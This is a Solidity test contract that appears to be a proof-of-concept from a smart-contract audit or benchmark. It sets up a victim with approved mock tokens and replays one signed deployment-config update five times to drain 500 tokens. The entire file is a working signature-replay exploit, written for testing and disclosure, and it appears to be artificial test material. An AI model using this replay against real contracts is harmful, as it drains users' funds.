// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address attacker = address(0xB0B);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup(alice);

        _measureToken(address(mockToken));
        _victim(alice);
        _attacker(attacker);

        string memory updatedConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(alice);
        uint256 balBefore = mockToken.balanceOf(alice);

        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, updatedConfig, sig
            );
        }
        vm.stopPrank();

        uint256 balAfter = mockToken.balanceOf(alice);
        assertEq(balBefore - balAfter, 500e18, "victim not drained by replay");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(alice);
        blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df),
            "https://example.com",
            address(mockToken)
        );
    }
}
